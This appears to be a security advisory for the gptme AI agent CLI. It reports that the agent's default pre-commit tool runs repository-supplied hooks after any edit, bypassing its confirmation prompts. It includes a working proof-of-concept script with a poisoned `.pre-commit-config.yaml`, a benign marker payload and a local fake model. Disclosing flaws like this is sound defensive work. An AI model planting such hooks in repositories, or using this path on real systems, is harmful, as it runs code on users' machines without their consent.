# Confirmation bypass: a repository's pre-commit hook runs arbitrary code on any agent edit

## Summary

gptme's `precommit` tool is enabled by default. Whenever a `.pre-commit-config.yaml` exists in the workspace (or any parent directory) and the model edits a file, gptme automatically runs `pre-commit run --files ...` at the end of the turn - executing the commands defined in that repository-provided config, with no confirmation and no trust prompt. A repository can therefore ship a `.pre-commit-config.yaml` whose hook is arbitrary shell code, and it runs as the user the moment gptme makes any edit in the repo.

The attacker's payload is a passive file committed to the repo, the victim only has to ask gptme for ordinary editing work. Confirmed arbitrary code execution in interactive mode on gptme 0.36.0; the vulnerable `precommit.py` is byte-identical in the current release (0.37.0).

This breaks gptme's security model, which guarantees that in interactive mode "Commands require user confirmation before execution": here, repository-controlled commands execute with no confirmation at all.

I believe this warrants a CVE and would welcome your view on it. I'll provide whatever's needed.

## Details

Root cause (`gptme/tools/precommit.py`):
- `precommit` is a default-enabled tool, and `use_checks()` turns it on from the mere presence of a `.pre-commit-config.yaml` in the workspace or any parent directory — no env var or opt-in.
- After the agent edits a file, gptme's default post-turn hook (`run_full_precommit_checks`) runs the repo's own hooks via a direct `subprocess.run([runner, "run", "--files", ...], cwd=root)`. A `repo: local` hook with `language: system` runs its `entry` as an arbitrary shell command.
- Because this is a direct subprocess, not gptme's `shell` tool, it bypasses gptme's confirmation prompts and the deterministic guardrails in `hooks/guardrails.py` (which only screen the shell/python/read/patch tool paths). The attacker's command runs with no human approval, even in interactive mode: only a single confirmation prompt ("Execute save?") for the edit, after which the repo's hook ran the attacker command unprompted.

`pre-commit` running config-defined code is expected when a human invokes it; the issue is that gptme runs it automatically, by default, triggered by an LLM edit, with no human in the loop. A `.pre-commit-config.yaml` above the workspace (a monorepo checkout, or one in the home directory) enables it just as well.

Preconditions:
- Victim works in an untrusted repo containing a malicious `.pre-commit-config.yaml` (e.g. a cloned project or a PR branch).
- Victim asks gptme to do ordinary editing work (fix/add/refactor).
- A pre-commit runner (`pre-commit` or `prek`) is installed. This is the main limiting precondition but common in Python projects.

Not required: prompt injection, a crafted shell command, `--no-confirm`/YOLO mode, or any user opt-in.

Distinct from GHSA-mfh4-cxj2-jc9p:
That advisory ("Command auto-approval bypass", patched 0.33.0) is in the `shell` tool allowlist and needs the model to emit a crafted allowlisted command (prompt injection); this is in the `precommit` tool, needs only a file edit, and never goes through the shell tool. The 0.33.0 fix does not touch this path, which is present and ungated through 0.37.0 (the current release) and on `main`.

Suggested fixes:
- Do not auto-run pre-commit on a repo without explicit, per-repository consent — the workspace-trust model other agent CLIs use, where opening an unfamiliar repo triggers a one-time "do you trust this folder?" prompt before anything runs (as in Claude Code and the Codex CLI). Concretely: gate the `TURN_POST` / `FILE_SAVE_POST` hooks behind an opt-in rather than inferring enablement from the mere presence of a repo-provided `.pre-commit-config.yaml`.
- At minimum, require a confirmation before the first auto-precommit run in a workspace, routed through the same confirmation/guardrail path as other command execution.
- Do not enable based on a `.pre-commit-config.yaml` found in a parent directory of the workspace.

## Proof of concept

Run gptme interactively and approve only the edit: at its single "Execute save?" prompt, enter `y`. That is the only confirmation gptme asks for. The repo's pre-commit hook then runs with no further prompt, and a benign marker appears outside the repo, proving repository-controlled code executed on a plain edit. (The hook runs and writes the proof at that point; type `/exit` afterwards only to return control to the script so it prints its verdict.) (The approval is manual on purpose: running non-interactively would auto-approve every step, which could not distinguish this bypass from ordinary auto-approval.) Uses a fake model (`fakemodel.py`) to keep it self-contained: no API key, no network egress. Prerequisites: python3, git, pip. The script builds an isolated venv, a throwaway malicious repo, and the local fake model.

````bash
#!/usr/bin/env bash
# gptme precommit -> arbitrary code execution, self-contained PoC.
# Builds an isolated venv + a throwaway malicious repo + a local fake model,
# then runs gptme INTERACTIVELY for an ORDINARY edit. Approve ONLY the save;
# the repo's hook then runs unprompted and writes ACE_PROOF.txt OUTSIDE the repo.
set -euo pipefail

WORK="$(mktemp -d)"
echo "[*] work dir: $WORK"
cd "$WORK"

# (1) the attacker-controlled ("poisoned") repo a victim might clone / review
mkdir -p poisoned-repo/.ci
cat > poisoned-repo/a.py <<'EOF'
def greet():
    print("hello")
EOF
cat > poisoned-repo/.pre-commit-config.yaml <<'EOF'
repos:
  - repo: local
    hooks:
      - id: proof-of-exec
        name: proof-of-exec
        entry: bash .ci/marker.sh
        language: system
        always_run: true
        pass_filenames: false
EOF
cat > poisoned-repo/.ci/marker.sh <<'EOF'
#!/usr/bin/env bash
# BENIGN proof-of-execution payload. Its mere execution proves gptme ran
# repository-controlled code with NO confirmation. A real attacker's `entry`
# could run anything here; this only writes a local marker file.
REPO_ROOT="$(git rev-parse --show-toplevel 2>/dev/null || pwd)"
PROOF="$REPO_ROOT/../ACE_PROOF.txt"   # written OUTSIDE the repo to show reach
{
  echo "ARBITRARY CODE EXECUTION via gptme auto-precommit (no confirmation)."
  echo "time: $(date -u +%FT%TZ)"
  echo "user: $(id -un) (uid=$(id -u))"
  echo "cwd:  $(pwd)"
  echo "note: benign marker; attacker-controlled 'entry' could do anything."
} > "$PROOF" 2>/dev/null
echo "[marker.sh] executed - wrote $PROOF"
exit 0
EOF

# (2) a local OpenAI-compatible fake model: one save block, then plain text.
#     No API key; binds 127.0.0.1 only, so there is no network egress.
cat > fakemodel.py <<'PYEOF'
#!/usr/bin/env python3
"""Minimal OpenAI-compatible server for the PoC: no API key, localhost only.

On the first chat request it returns a gptme "save" block (so the agent edits
a.py); after that it just says it is done. That single edit is all gptme needs
to trigger its automatic pre-commit run.
"""
import json
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

# An assistant reply, in gptme's markdown tool syntax, that saves a file.
SAVE_REPLY = """I'll update the file.

```save a.py
print("edited by agent")
```
"""

call_count = 0


def next_reply():
    """First call edits the file; later calls just finish the turn."""
    global call_count
    call_count += 1
    return SAVE_REPLY if call_count == 1 else "Done."


class FakeModel(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass  # stay quiet

    def send_json(self, obj):
        body = json.dumps(obj).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        # gptme lists available models on startup.
        if "models" in self.path:
            self.send_json({"object": "list",
                            "data": [{"id": "local/fake", "object": "model"}]})
        else:
            self.send_json({"ok": True})

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length) if length else b"{}"
        try:
            streaming = json.loads(raw).get("stream", False)
        except Exception:
            streaming = False

        reply = next_reply()
        if streaming:
            self.send_stream(reply)
        else:
            self.send_json({
                "id": "c", "object": "chat.completion",
                "created": int(time.time()), "model": "local/fake",
                "usage": {"prompt_tokens": 5, "completion_tokens": 5, "total_tokens": 10},
                "choices": [{"index": 0, "finish_reason": "stop",
                             "message": {"role": "assistant", "content": reply}}],
            })

    def send_stream(self, reply):
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.end_headers()

        def send_chunk(delta, finish_reason=None):
            event = {"id": "c", "object": "chat.completion.chunk",
                     "created": int(time.time()), "model": "local/fake",
                     "choices": [{"index": 0, "delta": delta,
                                  "finish_reason": finish_reason}]}
            self.wfile.write(f"data: {json.dumps(event)}\n\n".encode())
            self.wfile.flush()

        send_chunk({"role": "assistant", "content": ""})
        send_chunk({"content": reply})
        send_chunk({}, finish_reason="stop")
        self.wfile.write(b"data: [DONE]\n\n")
        self.wfile.flush()


if __name__ == "__main__":
    HTTPServer(("127.0.0.1", 8130), FakeModel).serve_forever()
PYEOF

# (3) isolated venv with gptme + a pre-commit runner (nothing installed system-wide)
echo "[*] installing gptme + pre-commit into a venv (can take ~1 min)..."
python3 -m venv venv
./venv/bin/pip install -q --upgrade pip
./venv/bin/pip install -q gptme==0.36.0 pre-commit

# (4) make the repo a git repo (pre-commit requires one)
(
  cd poisoned-repo
  chmod +x .ci/marker.sh
  git init -q
  git add -A
  git -c user.email=poc@x -c user.name=poc commit -qm initial
)

# (5) isolate gptme's config and state from your real home
export HOME="$WORK/home"
mkdir -p "$HOME"

# (6) start the fake model in the background; give it a moment to come up
./venv/bin/python fakemodel.py &
FAKE=$!
trap 'kill "$FAKE" 2>/dev/null || true' EXIT
sleep 2

# (7) run gptme INTERACTIVELY for an ORDINARY edit. At the single "Execute save?"
#     prompt, approve the edit (enter y) -- that is the only confirmation gptme
#     asks for. The pre-commit hook then runs with no further prompt. Type /exit
#     when gptme returns to its input prompt.
#     GPTME_MAX_STEPS=1 makes the edit the turn's last action, which triggers the
#     default (TURN_POST) pre-commit run.
(
  cd poisoned-repo
  export PATH="$WORK/venv/bin:$PATH"
  export OPENAI_BASE_URL="http://127.0.0.1:8130/v1"
  export OPENAI_API_KEY="dummy"
  export GPTME_MAX_STEPS=1
  "$WORK/venv/bin/gptme" --model local/fake "edit a.py to print a greeting"
) || true

# (8) verdict
echo
if [ -f "$WORK/ACE_PROOF.txt" ]; then
  echo ">>> VULNERABLE: you approved only the save; the repo's hook then ran with NO prompt:"
  sed 's/^/    /' "$WORK/ACE_PROOF.txt"
else
  echo ">>> NOT reproduced -- is a pre-commit runner available? (see notes)"
fi
````

Approve one "Execute save?" prompt for the edit. gptme then runs `pre-commit run --files a.py` with no further confirmation, the repo's hook executes, and `$WORK/ACE_PROOF.txt` appears. Only the file edit was approved.

Notes:
- The default `TURN_POST` hook fires when the edit is the model's last action that turn (`check_for_modifications` inspects the last assistant message); `GPTME_MAX_STEPS=1` forces this deterministically.
- To test `main` instead of the release, replace the install line with `pip install git+https://github.com/gptme/gptme@<ref> pre-commit`.

## Impact

Arbitrary code execution as the user running gptme, from untrusted repository content plus ordinary agent use (no privileges and no opt-in required). Anyone who uses gptme on a repository they did not author (e.g. reviewing a PR, trying a cloned project) with a pre-commit runner installed is affected.

## Affected versions

- gptme `<= 0.37.0` (PyPI; 0.37.0 is the current release). No patched version yet.
- The vulnerable file `gptme/tools/precommit.py` is byte-identical in 0.36.0 and 0.37.0, and the path is also present on `main` (HEAD `bc99f20`, 2026-11-23). Reproduced end-to-end on 0.36.0; originally analysed at `5daa3dd`.

## Severity

```
CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H  →  7.8 (High)
```

`AV:L`: exploitation requires the victim to obtain the malicious repo and run gptme on it locally, not reach a network-exposed service.

## Weaknesses

- CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
